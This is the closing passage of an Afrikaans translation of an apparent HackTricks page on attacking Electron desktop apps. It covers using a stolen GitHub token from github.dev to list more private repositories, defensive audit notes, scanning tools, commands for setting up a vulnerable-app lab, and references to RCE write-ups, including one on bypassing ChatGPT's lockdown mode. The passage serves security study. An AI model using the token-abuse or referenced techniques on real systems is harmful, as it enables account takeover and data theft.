- **Misbruik van vertroude werkruimtes:** as afgeleë/webwerkruimtes outomaties vertrou word, word plaaslike werkruimte-uitbreidings ’n waardevolle skakel tussen bewaarplekinhoud en bevoorregte redigeerderaksies.
- **Vergroting van die omvang ná kompromittering:** ondersoek ná die uitvoering van die uitbreiding watter tokens die redigeerder aan uitbreidings beskikbaar stel. In `github.dev` was die gesteelde GitHub-token geldig buite die oopgemaakte bewaarplek; ’n navraag aan `https://api.github.com/user/repos` het dus bykomende toeganklike private bewaarplekke opgelewer.

### <span class="translation-source-anchor" id="audit-notes"></span>Ouditnotas

- Behandel **die aanstuur van invoer vanaf webview na die gasheer** as ’n voorreggrens; moenie sintetiese sleutel- of klikgebeurtenisse uit onvertroude rame weer na die gasheer uitstuur nie.
- Dwing magtiging **binne** sensitiewe opdragte af. Moenie opdragkonteks aanvaar wat deur die oproeper verskaf word en interne vlae soos `skipPublisherTrust` kan stel nie.
- Moenie aanvaar dat dit voldoende is om uitvoerbare plaaslike uitbreidingskode te blokkeer nie; ondersoek ook **deklaratiewe bydraes** (`keybindings`, `menus`, `commands`, take) uit manifeste wat deur die werkruimte beheer word.
- Die regstellings van 3 Junie 2026 het `isTrusted` by aangestuurde gebeurtenisse gevoeg, die aanstuur van onvertroude sleutelgebeurtenisse in notebook-webviews gedeaktiveer en opgehou om installasieopdragkonteks te aanvaar wat deur die oproeper verskaf word.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Gereedskap**

Die saamgestelde **awesome-electronjs-hacking**-versameling bied bykomende navorsing, gereedskap en hulpbronne vir kwesbare toepassings.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) is ’n hulpmiddel om wanopstellings en sekuriteitsantipatrone in Electron-gebaseerde toepassings te identifiseer.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) is ’n oopbron-VS Code-inprop vir Electron-toepassings wat Electronegativity gebruik.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) kyk vir kwesbare derdeparty-biblioteke.
- [**Electro.ng**](https://electro.ng/) is ’n kommersiële hulpmiddel vir Electron-sekuriteitsontleding.

## <span class="translation-source-anchor" id="labs"></span>Laboratoriums

By [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) kan jy ’n laboratoriumoefening vind om kwesbare Electron-toepassings uit te buit.<sup>[[4]](#references)</sup>

Hierdie opdragte help jou om die laboratoriumoefening deur te werk:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Voormalige gepubliseerde adres vir bestaande boekmerke: [Electron-rekenaartoepassings](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Die roete vir die hele bladsy herlei hierheen; die historiese fragment word nie onderhou nie.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Uitvissing en die insameling van aanmeldbesonderhede in Electron-toepassings](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Willekeurige lêerlees in die Facebook Messenger-rekenaartoepassing](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: Misbruik van die gebrek aan konteksisolasie - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Werkswinkel oor die inbraak van moderne rekenaartoepassings met XSS en RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - ’n saamgestelde lys hulpbronne oor die (on)veiligheid van Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Misbruik van Electron-API’s: ’n aanvaller se eerste keuse](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Electron nodeIntegration RCE-payloads](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE met een klik in Electron-toepassings](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Die gevare van Electron se shell.openExternal() - talle weë na die uitvoering van kode op afstand](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Laat willekeurige URL’s toe en verwag dat willekeurige kode uitgevoer kan word](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Hoe RCE in ’n bekende Japannese kletshulpmiddel met ’n verouderde Electron-funksie bewerkstellig is](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop - Uitvoering van kode op afstand](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - Uitvoering van kode op afstand in beperkte modus (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Diefstal van ’n GitHub-token met een klik deur die inspuiting van sleutelbordgebeurtenisse in ’n VS Code-webview](https://blog.ammaraskar.com/github-token-stealing)
- [15] [VS Code-kwessie #319593: Webviews kan willekeurige sleutelbordkortpaaie in die hoofwerkruimte aktiveer](https://github.com/microsoft/vscode/issues/319593)
- [16] [VS Code-PR #319705: bevestig die oopmaak van notaboeke en hou op om die installExtension-konteks wat deur die aanroeper verskaf word, te aanvaar](https://github.com/microsoft/vscode/pull/319705)
- [17] [VS Code-PR #319813: blokkeer die programmatiese heruitstuur van webview-sleuteldrukke en -klikke in notaboek-webviews](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / plaaslike werkruimte-uitbreidings](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: Hoe ek binne 2 weke by elke groot IDE ingebreek het](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Inbraak by gewilde rekenaartoepassings terwyl nuwe aanvalsvlakke in Electron ontdek word](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Electron-sekuriteit](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [Electron BrowserWindow webPreferences](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: Ontleed enigiets deur omgekeerde ingenieurswese](https://github.com/morluto/rea)
- [24] [REA-rekonstruksie van JavaScript-artefakte](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [REA-werkvloeie oor verskeie lae vir JavaScript-toepassings](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – Omseiling van ChatGPT se inperkingsmodus](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
